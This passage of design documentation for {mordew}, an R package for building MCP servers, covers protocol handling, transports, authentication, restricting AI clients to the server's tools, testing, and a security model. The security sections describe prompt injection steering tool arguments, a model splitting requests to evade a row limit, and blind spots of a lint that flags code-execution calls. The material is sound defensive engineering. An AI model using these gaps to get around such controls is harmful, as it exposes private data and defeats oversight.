| Structured output          | Tool results as JSON, checked against a schema the tool declares      | `@mcpOutput` and `structuredContent`             |
| Icons                      | Images that clients show for tools, resources and prompts             | `@mcpIcon`                                       |
| Result content             | Text, image, audio, resource links and embedded resources, annotated  | `@mcpReturns content` and `content_*()`          |
| Pagination                 | Lists in pages, with a cursor                                         | One page; a cursor gets -32602                   |
| Tasks                      | Tool calls run in the background, followed, cancelled                 | `@mcpTask`, tied to the session                  |
| Progress                   | Notifications on how far a call got                                   | `report_progress()`                              |
| Logging                    | Messages from the server, from the levels the client asks for         | `log_message()`, `logging/setLevel` or `logLevel` |
| Cancellation               | The client stops a request it no longer needs                         | Built in: the worker is stopped                  |
| Elicitation                | The server asks the user, through the client, in a form or a web page | `@mcpConfirm`, `@mcpElicit`, `ask()`, `elicit_url()` |
| Sampling                   | The server asks the model of the client for a text                    | `@mcpSample`, `ask(input_sample())`              |
| Roots                      | The server asks the client for the directories it may work in         | `ask(input_roots())`                             |
| Error reporting            | Tool errors as `isError` results, protocol errors with standard codes | Built in                                         |
| Transports                 | stdio, and Streamable HTTP                                            | Both; HTTP with sessions, resumable SSE streams  |

The lists do not change while a server runs: the roclet writes the
registries at build time, so the server declares no `listChanged` and
sends no list change notification.

**2026-07-28.** A request that carries
`_meta["io.modelcontextprotocol/protocolVersion"]` follows the 2026-07-28
revision, without `initialize` or session; any other request follows
2025-11-25, so clients of both revisions share one server. Only
2026-07-28 is accepted in that field, and another version gets -32022
with the versions the server supports; a request without
`_meta["io.modelcontextprotocol/clientCapabilities"]` gets -32602.
`server/discover` returns the two versions, the capabilities and the
instructions. It and the lists carry `ttlMs: 3600000` and
`cacheScope: "public"`: they do not change while the server runs and are
the same for every caller, so a client or a proxy may keep them an hour.
A resource read carries `ttlMs: 0` and `cacheScope: "private"`: the
function of the package computes it at each read, and it may hold data
of the caller. Every
2026-07-28 result carries `resultType: "complete"` and the name and
version of the server in `_meta["io.modelcontextprotocol/serverInfo"]`.
`tools/list` keeps the order of the registry, the same at every request.
A resource not found gets -32602 instead of -32002, and `initialize`,
`ping`, `logging/setLevel`, `resources/subscribe`,
`resources/unsubscribe`, `tasks/result` and `tasks/list`, which
2026-07-28 removed, get -32601.

A 2026-07-28 client takes no request from the server, so a tool that
asks the user sends it no `elicitation/create`: it answers
`resultType: "input_required"` with the question in `inputRequests`,
under the key `mordew-question`, and runs once the client sends the
same call again with the answer in `params.inputResponses`, checked as
for 2025-11-25. The retry carries the name and the arguments again, so
the server keeps nothing between the two rounds and sends no
`requestState`; the answer is not tied to the arguments of the first
round. `elicit_url()` gives a 2026-07-28 `tools/call`, `prompts/get` or
`resources/read` an `input_required` result with the page, under its
ID, instead of -32042: at the retry the function runs again and decides
from its own state whether the user is done, and a retry where the user
declined or dismissed the page gets an error. A completion that calls
`elicit_url()` gets -32603, since only those three methods may ask. A
tool with both a form and a page asks the form again after the page,
since a retry needs to carry only the answers of the last round. A
client that did not declare the form mode, or the URL mode, gets -32021
with the capability it lacks, and `inputResponses` that are not an
object of results get -32602.

Tasks for 2026-07-28 clients follow the `io.modelcontextprotocol/tasks`
extension, which `server/discover` declares. The client declares it in
the `extensions` of its capabilities, and the server decides: a tool
with `@mcpTask optional` or `@mcpTask required` runs as a task for such
a client, and the call answers `resultType: "task"` with the fields of
the task at the top of the result, `ttlMs` an hour and `pollIntervalMs`
a second; `params.task` is ignored. For a client without the extension,
a tool with `@mcpTask optional` runs at once, and one with
`@mcpTask required` gets -32021, as `tasks/get`, `tasks/update` and
`tasks/cancel` do. `tasks/get` gives the status of the task and, at the
end, the result of the tool as `completed`, even a result with
`isError`, or the JSON-RPC error as `failed`. `tasks/cancel` stops a
task and `tasks/update` passes answers; both answer an empty result, and
a task they do not know gets -32602. A tool that calls `elicit_url()`
during a task puts the task in `input_required`, with the page in the
`inputRequests` of `tasks/get`, under the ID of the elicitation followed
by the number of the round, since a key never comes back during a task:
a `tasks/update` that accepts runs the tool again in the same task, one
that declines ends the task with an `isError` result, and a client that
cannot open a page gets a task `failed` with -32021. `tools/list` leaves
out `execution`, which 2026-07-28 does not define. A 2026-07-28 task
sends neither progress nor logs.

A 2026-07-28 client listens with `subscriptions/listen`, which replaces
`resources/subscribe` and the GET stream, and whose `notifications` say
what it wants: `resourceSubscriptions`, URIs of resources, and
`taskIds`, IDs of tasks, which need the tasks extension or get -32021.
A filter that is missing or malformed gets -32602. The server first
sends `notifications/subscriptions/acknowledged` with what it watches:
the URIs of resources it has, and the tasks of the same client that
exist; it leaves out the list changes, since its lists never change.
Then it sends `notifications/resources/updated` for each update of
those resources, and `notifications/tasks`, with the task as `tasks/get`
shows it, each time one of those tasks changes status. Each message
carries the ID of the request in
`_meta["io.modelcontextprotocol/subscriptionId"]`, so one client can
hold several subscriptions. The request gets no answer while it lasts:
over stdio the client ends it with `notifications/cancelled`, and over
HTTP its POST gets an SSE stream that stays open until the client closes
it. The server sends no closing answer.

### Runtime and process model

- **The server owns its process.** `run_mcp_server()` blocks the R
  process that calls it: it is meant to be the main loop of a dedicated
  process, never something run inside another app.
- **Transports.** With stdio, each desktop client spawns its own R
  process: one user, no auth. With HTTP, one shared server serves many
  users, so it needs authentication and a concurrency strategy.
- **Concurrency.** R is single-threaded: a server that runs tools in its
  own process runs one call at a time. **Asynchronous execution is a
  hard requirement for production**: a server that blocks on every call
  cannot serve several users. Over both transports, the front only reads
  messages and answers `initialize`, `ping` and the lists; tool calls,
  resource reads, prompt gets and completions run in a pool of mirai
  workers, one R process each, 1 over stdio and 4 over HTTP by default.
  Over stdio, a thread of nanonext reads stdin in the background, so the
  front keeps reading while a tool runs. See [Scaling an HTTP
  deployment](#scaling-an-http-deployment).
- **State.** Tools must be stateless, so that any process can answer
  any call.
- **Malformed input never stops the server.** A line that is not JSON
  gets a -32700 error, a message that is not a request object or has no
  string `method` gets -32600, and a tool call without a string `name`,
  or whose `params` or `arguments` are not objects, gets -32602; the
  server then reads the next line. Messages are read
  and written as UTF-8 whatever the locale, as the specification
  requires, and numbers are written without rounding.

### Why not build on mcptools

[mcptools](https://posit-dev.github.io/mcptools/) is the obvious base:
maintained by Posit, stdio and HTTP, deployable on Posit Connect.
`{mordew}` still ships its own protocol layer, for three reasons, read
in the mcptools source (development version 1.0.3.9000, commit 714803b).

1. **What `{mordew}` would reuse is the cheap part**: the stdio loop and
   the `tools/list` and `tools/call` dispatch, about 130 lines of base R
   and jsonlite.
2. **What `{mordew}` needs, mcptools does differently or not at all.**
   `mcp_server()` only takes `tools`, `type`, `host`, `port` and
   `session_tools`; everything else is internal code, so each point
   means wrapping or replacing it:
   - the server identity is fixed ("R mcptools server", version 0.0.1),
     where `{mordew}` takes it from the package;
   - arguments are not validated, R errors become JSON-RPC errors
     (-32603) instead of `isError` results, and data frames go through
     `paste()`, where `{mordew}` has its own validation and return
     conventions;
   - the schema comes from an ellmer internal and cannot carry `min`,
     `max` or `pattern`;
   - HTTP is synchronous: the request handler runs the tool itself, so a
     slow call blocks every client, where `{mordew}` hands calls to a
     worker pool.
3. **The dependency would reach every deployed server.** A generated
   package depends on `{mordew}` at runtime, so mcptools' eleven direct
   imports (httpuv, httr2, nanonext, processx…) would come with it,
   against minimal runtime `Imports` (see [Design
   decisions](#design-decisions)).

The client side follows. Contract tests need the raw JSON-RPC response,
which `mcp_tools()` turns into ellmer objects; over stdio it also waits
4 seconds at most and does not check response ids. A minimal stdio
client of our own serves both `call_tool()` and `run_dev()`: it starts
the server, opens a 2025-11-25 session, returns the raw response that
carries each request's id, waits up to a configurable timeout, and
reports the end of the server's stderr when the server stops. On
Windows, writing a request larger than the pipe buffer to a server that
does not read its stdin blocks until the server reads or exits: the
timeout only applies to the answer.

The cost: following the specification becomes `{mordew}`'s work (see
[Risks](#risks)), and Posit Connect needs `{mordew}`'s own engine rather
than mcptools' `engine: mcptools` (see [Posit Connect](#posit-connect)).

### Connecting external clients

Claude Code:

```bash
claude mcp add runlog -- Rscript --no-init-file -e "runlog::run_mcp_server()"
```

Claude Desktop (`claude_desktop_config.json`):

```json
{
	"mcpServers": {
		"runlog": {
			"command": "Rscript",
			"args": ["--no-init-file", "-e", "runlog::run_mcp_server()"]
		}
	}
}
```

`--no-init-file` is not cosmetic: a user `.Rprofile` that prints to
stdout corrupts the JSON-RPC stream before the first message.

`mcp_client_config("claude_desktop")` writes this snippet for the
package, with the full path of the current `Rscript`: a desktop app may
not find `Rscript` on its `PATH`.

Over HTTP, the server runs on its own and clients connect to its URL:

```r
# in a dedicated R process: 127.0.0.1:8000, 4 workers, 60-second calls,
# 8 calls waiting at most
runlog::run_mcp_server(
  transport = "http"
)
```

```bash
claude mcp add --transport http runlog http://127.0.0.1:8000/mcp
```

It follows the Streamable HTTP transport of MCP 2025-11-25: a POST gets
a JSON response, or an SSE stream when the server sends messages before
its answer, a notification 202, a GET on the MCP endpoint an SSE
stream (below), another method 405, a path other than
`/mcp`, `/health` and `/elicitation/complete` (see [Asking the
user](#writing-a-tool)) 404; an `Origin` other than `localhost` gets 403
(against DNS rebinding), an `MCP-Protocol-Version` other than
2025-11-25 and 2026-07-28 400 with -32022, and a body
over 1 MiB 400, refused by the HTTP server of nanonext before the request
reaches `{mordew}`. It
listens on `127.0.0.1` only by default, as the specification recommends
for a local server.

**2026-07-28 requests** need no session. Their `MCP-Protocol-Version`
header must be the version in their `_meta`, or they get 400 and -32020;
a request sent with `MCP-Protocol-Version: 2026-07-28` and no version in
its `_meta` gets 400 and -32602, since it lacks a required field.
Their `Mcp-Method` header must be their method, and their `Mcp-Name`
header the name or URI of a `tools/call`, `prompts/get` or
`resources/read`, or the task ID of a `tasks/get`, `tasks/update` or
`tasks/cancel`, decoded first when it comes as `=?base64?…?=`; otherwise they get
400 and -32020 too, so that a proxy that routes on the headers and the
server that runs the body see the same request.
`@mcpHeader region Region` marks the parameter `region` of a tool with
`x-mcp-header`: a 2026-07-28 client over HTTP mirrors its value into an
`Mcp-Param-Region` header, so that a proxy can route on it, and a call
whose header does not match the argument gets 400 and -32020. The
parameter must be a string, an integer or a boolean that the model
gives, and the header names of a tool must be unique whatever their case.
A header value that comes as `=?base64?…?=` must be strict Base64,
padded and in its alphabet.
A 2026-07-28 request the server refuses for its `_meta`, or that needs a
capability the client did not declare (-32021), gets 400, and one with
a method the server does not know 404. A client cancels a 2026-07-28
request by closing its stream. The server only learns it when a write
fails, so it writes an SSE comment every 15 seconds on an open stream of
a 2026-07-28 request; once a write fails, it cancels the request as
`notifications/cancelled` does over stdio: a subscription ends, a call
leaves the queue or its worker stops, and a call that runs as a task
goes on. A request that has not opened its stream, such as a tool call
that sends neither progress nor logs, runs to its end. A 2025-11-25
stream that closes cancels nothing, since the client can resume it.

**Sessions.** The answer to `initialize` carries an `MCP-Session-Id`
header, a random 128-bit ID that the client sends back with every
request. The session keeps what the client declared it can do, and lets
the server tell whose request a message is about, since each client
numbers its own requests. A request with a session the server does not
know, or no longer knows, gets 404, so that the client opens a new one;
`DELETE` on `/mcp` ends a session, and the server forgets a session idle
for an hour. A request without a session is still served, but can be
neither cancelled nor asked a question.

**Resuming a stream.** In a session, the SSE stream of a POST opens with
an event that carries only an ID, and numbers the events after it: the
ID names the stream and the place of the event in it. When the
connection drops, the call goes on. The client sends a GET on `/mcp`
with its session and the `Last-Event-ID` it got last; the server sends
again the events that followed, then the rest of the stream on that
connection. The server keeps a stream until five minutes after its
answer, and a `Last-Event-ID` of a stream it does not know gets 400.
Without a session, the events carry no ID and a dropped stream is lost.

**Listening.** A GET on `/mcp` with a session and without
`Last-Event-ID` opens an SSE stream that stays open, for the messages
that the server sends outside the answer to a request: the updates of
the resources that the session subscribed to, the end of a URL
elicitation, and the progress, the logs and the status of its tasks. It
opens with the same
empty event and numbers its events as the stream of a POST does, and
resumes the same way. The server sends each message on one stream only,
so a new GET of the session takes over from the one before. A GET
without a session gets 400. The server keeps the events of that stream
for as long as the session lives.

With a token, every request but `GET /health` must send
`Authorization: Bearer <token>`, or gets a 401 with
`WWW-Authenticate: Bearer`; the token is compared in constant time. It
comes from the `MORDEW_TOKEN` environment variable by default. The token
is optional: a proxy or a gateway in front may authenticate the clients
instead, or the network may be private. Serving on another host than
`127.0.0.1`, `localhost` or `::1` without one prints a warning at
start-up, so that an open server does not go unnoticed.

The 403, 404, 401, 405 and 400 above are settled on the headers, before
the request reaches the front; the HTTP server has read the body by then,
at most 1 MiB.

```bash
MORDEW_TOKEN=... Rscript -e "runlog::run_mcp_server(transport = 'http', host = '0.0.0.0')"
claude mcp add --transport http runlog http://server:8000/mcp --header "Authorization: Bearer ..."
```

A shared token suits an internal deployment. It is not the OAuth 2.1
authorization of the MCP specification: one secret for every user, no
identity, no expiry, and no discovery for clients that only speak
OAuth. `{mordew}` does not plan OAuth: a deployment that needs it puts a
gateway that handles it in front of the server.

`GET /health` answers `200` with `{"status":"ok"}` from the front, even when every
worker is busy: it is the probe for load balancers, Docker and
Kubernetes. Another method on `/health` gets a 405.

### A Claude Code session restricted to the server

Claude Code has no `--mcp-only` flag, but a few flags give the same result,
and it is enforced, not just requested:

```bash
claude \
  --tools "" \
  --strict-mcp-config \
  --mcp-config ./runlog.json \
  --no-chrome \
  --disallowedTools "mcp__ide" \
  --allowedTools "mcp__runlog__*" \
  --permission-mode dontAsk
```

where `runlog.json` holds the Claude Desktop snippet above.

| Flag                              | Effect                                                                                                             |
| --------------------------------- | ------------------------------------------------------------------------------------------------------------------ |
| `--tools ""`                      | Removes every built-in tool (Bash, Read, Edit, web access…). MCP tools are not affected.                           |
| `--strict-mcp-config`             | Loads only the servers passed with `--mcp-config`, ignoring `.mcp.json`, user configuration and other MCP sources. |
| `--mcp-config ./runlog.json`      | Loads the `{mordew}` server.                                                                                       |
| `--no-chrome`                     | Turns off Claude in Chrome, whose browser tools (`javascript_tool`…) `--strict-mcp-config` keeps.                  |
| `--disallowedTools "mcp__ide"`    | Removes the tools of the IDE server, which Claude Code connects to by itself in an IDE's integrated terminal and `--strict-mcp-config` keeps (`executeCode` runs Python in the Jupyter kernel). A deny rule naming a whole server removes its tools from the model's context. |
| `--allowedTools "mcp__runlog__*"` | Approves the server's tools without prompting. It only changes permissions: it removes nothing.                    |
| `--permission-mode dontAsk`       | Denies every call that would ask for permission, so only the approved tools can act, even if a later Claude Code version adds another source of tools. Calls that never ask, such as reads, still run. |

`--disable-slash-commands` also turns off skills and slash commands,
`/mcp` included: to see the server's status, run the command without it.
In such a session, the model cannot run shell commands or read files: those
tools simply do not exist. The only built-in tool left is
`EndConversation`, which only ends the conversation. One caveat: when an organisation deploys a
managed `managed-mcp.json`, Claude Code exits at startup if
`--strict-mcp-config` is passed. See the [CLI
reference](https://code.claude.com/docs/en/cli-reference) and the [MCP
documentation](https://code.claude.com/docs/en/mcp).

`mcp_client_config("claude_code")` writes this command and its
configuration file, which `add_mcp_client_config()` saves at the package
root and adds to `.Rbuildignore` and `.gitignore` (it holds the path of
the current `Rscript`). The command has
`--disable-slash-commands` (checked with Claude Code 2.1.331 on
2026-11-24, in an IDE terminal with Claude in Chrome installed: the
session lists only the server's tools and `EndConversation`).

### Restricting other MCP clients

Claude Code is the only client found so far with a documented,
all-or-nothing switch for built-in tools. Elsewhere, restriction goes
through configuration, is partial, and is sometimes explicitly described
as not being a security mechanism. Checked in November 2026:

| Client                                                                           | Remove built-in tools                                                                                                                                                   | Restrict MCP servers and tools                                                                  | How far it goes                                                                                                                                                                                                       |
| -------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| [Claude Code](https://code.claude.com/docs/en/cli-reference)                     | `--tools ""` removes every built-in tool                                                                                                                                | `--strict-mcp-config` + `--mcp-config`; `--no-chrome` and `--disallowedTools "mcp__ide"` for the Chrome and IDE servers; `--permission-mode dontAsk` | Enforced: the tools are not in the session.                                                                                                                                                                           |
| [Codex CLI](https://github.com/openai/codex/issues/6049)                         | `features.shell_tool = false` (or `codex --disable shell_tool`). Other features (`multi_agent`, `view_image`, `web_search = "disabled"`…) can be turned off one by one. | `mcp_servers.<id>.enabled_tools` and `disabled_tools`                                           | Partial: no official MCP-only mode (the request is still open). Three MCP resource tools (`list_mcp_resources`, `list_mcp_resource_templates`, `read_mcp_resource`) cannot be disabled; they only read MCP resources. |
| [Gemini CLI](https://geminicli.com/docs/reference/configuration/)                | `tools.core` (allowlist) or `tools.exclude` (deprecated), tool by tool; no documented "none" option                                                                     | `mcp.allowed` or `--allowed-mcp-server-names`; per-server `includeTools` and `excludeTools`     | Partial: [the documentation](https://geminicli.com/docs/cli/enterprise/) says these settings should not be considered a foolproof security boundary.                                                                  |
| [VS Code, Copilot](https://code.visualstudio.com/docs/agent-customization/tools) | Tool picker per request; a custom agent with its own tool list for a reusable selection                                                                                 | Same picker, per server and per tool; enterprise allowlist of MCP servers                       | Per session or per agent, configured in the editor.                                                                                                                                                                   |

Two consequences for `{mordew}`:

1. **The server is the security boundary, not the client.** Whatever the
   client, the closed tool list, argument validation, limits and
   OS-level isolation described in the [security model](#security-model)
   must hold on their own.
2. **`mcp_client_config()` generates the most restricted configuration
   each client allows**, and says plainly when that restriction is
   partial. It is a development tool: it does not contain a client in
   production. Neither can the server, which MCP never shows the
   client's other tools or the conversation: containing the client is
   the job of whoever deploys it.

### Trying the tools

| Way                                                                        | Model                                           | Version served                                           | What for                                                                                       |
| -------------------------------------------------------------------------- | ----------------------------------------------------------------- | -------------------------------------------------------- | ---------------------------------------------------------------------------------------------- |
| `call_tool()`                                                              | none                                            | development, after `devtools::load_all()`; or installed  | one call and its exact result, in the console or in a test                                     |
| [MCP Inspector](https://github.com/modelcontextprotocol/inspector)        | none                                            | the command it is given                                  | list the tools, fill their arguments in a form, read the raw protocol messages                 |
| `run_dev()`                                                                | an ellmer chat, or Claude Code with `client = "claude"` | development                                              | see by hand which tool the model picks, and with which arguments                               |
| `add_mcp_client_config()` and its [restricted Claude Code session](#a-claude-code-session-restricted-to-the-server) | Claude Code                                     | installed                                                | the package as its users will get it                                                           |
| `dev/evals.R`, from `use_evals()`                                          | Claude Code                                     | development                                              | the check of `run_dev()`, automated over a set of questions, several runs each                 |

`call_tool()` runs outside tests too, given the package:

```r
devtools::load_all()
mordew::call_tool(
  "summarise_runs",
  list(
    year = 2025
  ),
  package = "runlog"
)
```

The MCP Inspector starts the server from its command and arguments: the
ones `mcp_client_config()` writes. With version 2.16.0, its own options
come first and the server command after `--`, or it takes `-e` for one
of its options (checked on 2026-11-25):

```bash
npx @modelcontextprotocol/inspector@2.16.0 --cli --method tools/list -- \
  Rscript --no-init-file -e "runlog::run_mcp_server()"
```

`call_tool(client = "inspector")` runs the same call through it.

### Development loop: `run_dev()`

`{mordew}` ships no chat, but it gives a quick way to talk to the package's
tools while developing them, the way `golem::run_dev()` runs a Shiny app
under development. It works with ellmer, or with the `claude` CLI:

```r
# any model provider, through ellmer (needs an API key)
mordew::run_dev(
  client = "ellmer",
  chat = ellmer::chat_anthropic(),
  ui = "console"
)

# the `claude` CLI and its login, for example a Claude subscription
mordew::run_dev(
  client = "claude"
)
```

In both cases, the stdio server runs the development version of the
package (`Rscript --no-init-file -e "pkgload::load_all(<path>, quiet = TRUE); <package>::run_mcp_server()"`);
with `client = "claude"`, `run_dev()` first writes a temporary MCP
configuration that starts it. Then:

|                             | `client = "ellmer"`                                                                 | `client = "claude"`                                                                              |
| --------------------------- | ----------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------ |
| Connects to the server with | `{mordew}`'s stdio client, whose tools become ellmer tools, then `chat$set_tools()`; the server's instructions join the chat's system prompt | `--mcp-config` pointing to the temporary configuration                                           |
| Opens                       | `ellmer::live_console()`, or `ellmer::live_browser()` with `ui = "browser"`         | nothing: it prints the command to paste in a terminal, such as the IDE's integrated terminal    |
| Model and billing           | any ellmer provider or a local model; API key in the environment, billed per token  | the user's Claude Code login, for example a Claude subscription                                  |
| Other tools available       | none: ellmer only sends the server's tools                                          | none: the session is [restricted to the server](#a-claude-code-session-restricted-to-the-server) |

With `client = "claude"`, the command `run_dev()` prints is:

```bash
claude --tools "" --strict-mcp-config \
  --mcp-config /tmp/runlog-mcp.json --no-chrome \
  --disallowedTools "mcp__ide" --allowedTools "mcp__runlog__*" \
  --permission-mode dontAsk --disable-slash-commands
```

Claude Code is a full-screen terminal interface, so it cannot run inside
the R console: the command is printed rather than launched. For a
one-off question from R, `claude -p`, with the same flags, returns the
answer and the tool calls: that is how `run_evals()` asks its questions,
with `--output-format stream-json`.

The tools go through MCP, exactly as they will for any other client:
same schema, same validation, same serialisation. Each tool call is
shown with its arguments, so it is clear at once whether the model picks
the right tool. One exception with ellmer 0.3.2: it sends tool results to
the model as text, so an `image` tool reaches the model as a line saying
an image was returned.

Things to keep in mind:

- The server runs in its own process: changing a tool means restarting
  `run_dev()`, after `devtools::document()` when its roxygen tags changed,
  since the registry comes from them.
- In stdio mode, nothing but protocol messages may reach stdout:
  `Rscript` runs with `--no-init-file` (a user `.Rprofile` may print)
  and package loading must stay quiet. Tools run in a worker, whose
  output never reaches the stream, so a `cat()` or `print()` left in a
  tool goes nowhere; the front writes the messages to the C-level stdout.
- `run_dev()` is a manual version of the level 3 tests: evals automate
  the same loop over a set of questions.

---

## Testing strategy

Testing is at the core of `{mordew}`. There are three levels, plus
security tests.

| Level        | Question answered                                            | Tooling                                 | Where it runs                    |
| ------------ | ------------------------------------------------------------ | --------------------------------------- | -------------------------------- |
| 1. Unit      | Does the function compute the right result?                  | testthat                                | `R CMD check`, CI                |
| 2. Contract  | Is the tool exposed correctly over MCP?                      | `{mordew}` helpers + testthat snapshots | `R CMD check`, CI                |
| 3. Behaviour | Does the model pick the right tool with the right arguments? | evals through the `claude` CLI          | separate CI job, before releases |
| Security     | Does the tool resist hostile arguments?                      | `{mordew}` helpers                      | `R CMD check`, CI                |

**Level 2, the contract**, is the one nobody covers today. It checks that:

- every parameter is documented and typed, and every typed parameter exists
- the generated JSON schema matches a snapshot, so that any change to a
  tool's interface shows up in review as a breaking change
- return values serialise to valid MCP content
- errors come back as `isError` results, not as crashes
- a full round-trip works through a real MCP client over stdio

```r
test_that("summarise_runs is exposed with a stable schema", {
  expect_tool_schema(
    tool = "summarise_runs"
  )
})

test_that("summarise_runs answers through a real MCP client", {
  skip_on_cran()
  res <- call_tool(
    tool = "summarise_runs",
    args = list(
      year = 2025
    ),
    transport = "stdio"
  )
  expect_false(
    res$isError
  )
})
```

`add_tool()` writes the schema snapshot test with the tool. `call_tool()`
starts the package's server in a separate R process and talks to it
through `{mordew}`'s stdio client, one server per call so that no state
leaks between tests: under `devtools::test()` the server loads the
development version with `pkgload::load_all()`, under `R CMD check` it
runs the installed package. A protocol error (an unknown tool) is an R
error; a tool error is an `isError` result, which `expect_tool_error()`
checks, with an optional pattern on its message. `read_resource()` reads
a resource the same way, through `resources/read`, and returns the
result, a list with `contents`; an unknown URI, or a resource that fails,
is an R error. `expect_resource()` reads it and expects its text to match
a pattern; `add_resource()` writes that test with the resource.
`get_prompt()` and `expect_prompt()` do the same for a prompt, through
`prompts/get`, and `add_prompt()` writes that test with the prompt.
`expect_structured_output()` calls a tool and checks its
`structuredContent` against its `@mcpOutput`, as the specification asks
clients to.

With `client = "inspector"`, `call_tool()` makes the same call through the
MCP Inspector, the reference client of the MCP project, run with `npx`
in its CLI mode, pinned to the version checked. The server and
`{mordew}`'s client share one reading of the protocol, so a mistake in it
would pass unnoticed between them: a client written by others catches it.
Both clients give the same result shape, so a test can compare them.
`client = "inspector"` is not supported on Windows yet, hence the
`skip_on_os()`:

```r
test_that("summarise_runs answers the same through the MCP Inspector", {
  skip_on_cran()
  skip_on_os(
    "windows"
  )
  args <- list(
    year = 2025
  )
  expect_identical(
    call_tool(
      "summarise_runs",
      args,
      client = "inspector"
    ),
    call_tool(
      "summarise_runs",
      args
    )
  )
})
```

**Level 3, behaviour**, uses evals: each case is a user prompt with the
tool calls to accept, scored over several runs. Evals need the `claude` CLI
logged in or an API key, cost one request per run and are not
deterministic, so they live in `dev/`, out of `R CMD check`, and run in a
separate CI job started by hand, before releases and whenever a tool
description, the system prompt or the model changes.

```r
# dev/evals.R, written by use_evals()
cases <- list(
  mordew::eval_case(
    "Show me my long runs in 2024.",
    mordew::tool_call(
      "get_runs",
      year = 2024,
      type = "long"
    )
  ),
  mordew::eval_case(
    "What will the weather be in Brussels tomorrow?"
  )
)

results <- mordew::run_evals(
  cases,
  runs = 5
)
mordew::assert_pass_rate(
  results
)
```

`run_evals()` asks each question through a Claude Code session restricted
to the package's server, in its development version, and checks every call
the model makes: each argument on its own terms (`partial()` accepts part
of a name), any of the answers of the case, all the calls of an answer, and
no call for a case without an answer. It flags a run that takes more calls
than the longest answer. `assert_pass_rate()` stops when a case passes in
less than 80% of its runs: a rate per case, so that a case that always
fails cannot hide among the others. When `ANTHROPIC_API_KEY` is set, as
in the CI workflow, the session runs with `--bare`, which leaves out the
developer's `CLAUDE.md`, memory, hooks and plugins: that run is the
reference. Without it, `--bare` would ignore a subscription login, so a
local run on a subscription still reads that configuration. The `claude`
CLI inherits R's environment: a key in `.Renviron` makes local runs use
it, billed per token, even when the shell has none.

**Security tests** feed hostile arguments to each tool. Wrong types and
values outside the schema never reach it: validation rejects them first,
for every tool. What the schema accepts does reach it, so
`expect_hostile_safe()`, which `add_tool()` writes in the tests of each
tool, starts from valid arguments and replaces one at a time by each
extreme value its schema accepts: an empty or a 100,000-character string,
the bounds of a number, or the largest numbers when it has none. Every
call must get an answer, success or `isError`: a server that hangs, or a
tool that stops the worker running it, fails the test. A success can still leak data, which no generic
test can judge: paths outside the allowed scope are kept out by a
`pattern` on the argument and by OS-level isolation in production.
`check_tools()`, which the package template runs in a test, reads the
code of every function of the package and flags the calls through which
an argument could become code (`eval()`, `parse()`, `source()`,
`system()` and similar). It only sees direct calls to these functions in
the body of a function: a function passed as a value
(`lapply(x, eval)`), a call by name (`do.call("system", ...)`), a call in
a default argument, or another way to run code (`pipe()`,
`glue::glue()`, `rlang::eval_tidy()`, `processx::run()`) goes unnoticed,
so a clean result is not a proof.

The helpers: `call_tool()`, `expect_tool_error()`, `read_resource()`,
`expect_resource()`, `get_prompt()`, `expect_prompt()`,
`expect_structured_output()`, `expect_tool_schema()`, `use_evals()`, `eval_case()`, `tool_call()`,
`partial()`, `run_evals()`, `assert_pass_rate()`, `check_tools()`,
`expect_hostile_safe()`, `expect_conformance()`.

`expect_conformance()` serves the package over HTTP and runs scenarios of
the official conformance suite against it, through `npx`: by default the
twelve that need no tool of the suite, such as `server-initialize`,
`tools-list` or `dns-rebinding-protection`. `mcp_client()`,
`mcp_request()` and `mcp_close()` talk to any MCP server over stdio, as
`call_tool()` does inside.

**The official conformance suite.** `Rscript dev/conformance.R` builds a
test package from `dev/conformance/`, with the tools, resources and
prompts that the official MCP conformance suite calls, serves it over
HTTP, and runs version 0.2.0-alpha.12 of
`npx @modelcontextprotocol/conformance server` against it; it needs
Node, and its arguments go to the suite, such as `--scenario
tools-list`. The suite runs its scenarios at once, so the server answers
up to 100 tool calls and 1000 task requests per second there, and runs
32 tasks at once. Its 72 checks of 2025-11-25 pass, and with
`--requirements 2026-07-28`, its 194 checks of 2026-07-28, those of the
tasks extension and of the pending scenarios included.

---

## Security model

### Principles

1. **The tool list is the security boundary, not R.** The model can only
   call what the server exposes, but anything a tool can do, the model
   can trigger.
2. **Arguments are untrusted input.** The model generates them, and the
   content it reads (data, documents, web pages) can steer it through
   prompt injection.
3. **Everything a tool returns leaves your infrastructure.** The model
   provider reads every result, unless the model is self-hosted.
4. **Instructions are not enforcement.** Telling a client "only use this
   MCP server" is a preference the model usually follows, not a guarantee.
   Only the tools actually available to it are enforced. In a default
   Claude Desktop or Claude Code setup, a `{mordew}` server sits next to
   other connectors and built-in tools that we do not control. Only two
   setups control the full tool list: a client we build ourselves (see
   [Clients we build ourselves](#clients-we-build-ourselves)), and a
   [Claude Code session restricted to the
   server](#a-claude-code-session-restricted-to-the-server).

[Posit warns](https://tidyverse.org/blog/2025/07/mcptools-0-1-0/) that
mixing MCP servers can create the "lethal trifecta": access to private
data, exposure to untrusted content, and a way to send data out. A
`{mordew}` server holds the first one by design, so the other two must be
kept away.

### Controls

| Risk                                  | Control                                                                                                                                                                                                                                      |
| ------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Arbitrary code execution              | No free-form "run R code" tool. `check_tools()` statically flags `eval(parse())`, `system()`, `source()` and similar direct calls in tool code: a lint, not a proof.                                                                         |
| Malformed or hostile arguments        | Validation generated from the schema, before the function runs.                                                                                                                                                                              |
| R can still reach the system          | OS-level isolation in production: non-root container, read-only file system, restricted network egress. On Linux, per-call sandboxing with `unix::eval_safe()` or [RAppArmor](https://cran.r-project.org/web/packages/RAppArmor/index.html). |
| Runaway calls                         | Over HTTP, a timeout per call (60 seconds by default) and a bounded queue; over stdio and HTTP, at most `run_mcp_server(tool_calls = )` tool calls and `completions = ` completion requests per second (10 each by default), `task_requests = ` task requests (20), and `tasks = ` tasks running at once (8). |
| Terminal codes in outputs             | Every text sent to clients loses its terminal colours (ANSI escape sequences) and the control characters other than tab and line breaks. |
| Data leakage to the model provider    | Aggregated outputs by default, `@mcpLimit rows`, and, on the client side, the option of a self-hosted model. Known limit: `@mcpLimit rows` caps one call, not a conversation: a model can split its request to get around it. |
| Unauthorised access to an HTTP server | A shared bearer token, or a proxy that authenticates in front, with a warning when the server is open beyond the machine; for OAuth 2.1 as in the MCP authorization specification, a gateway in front of the server. |
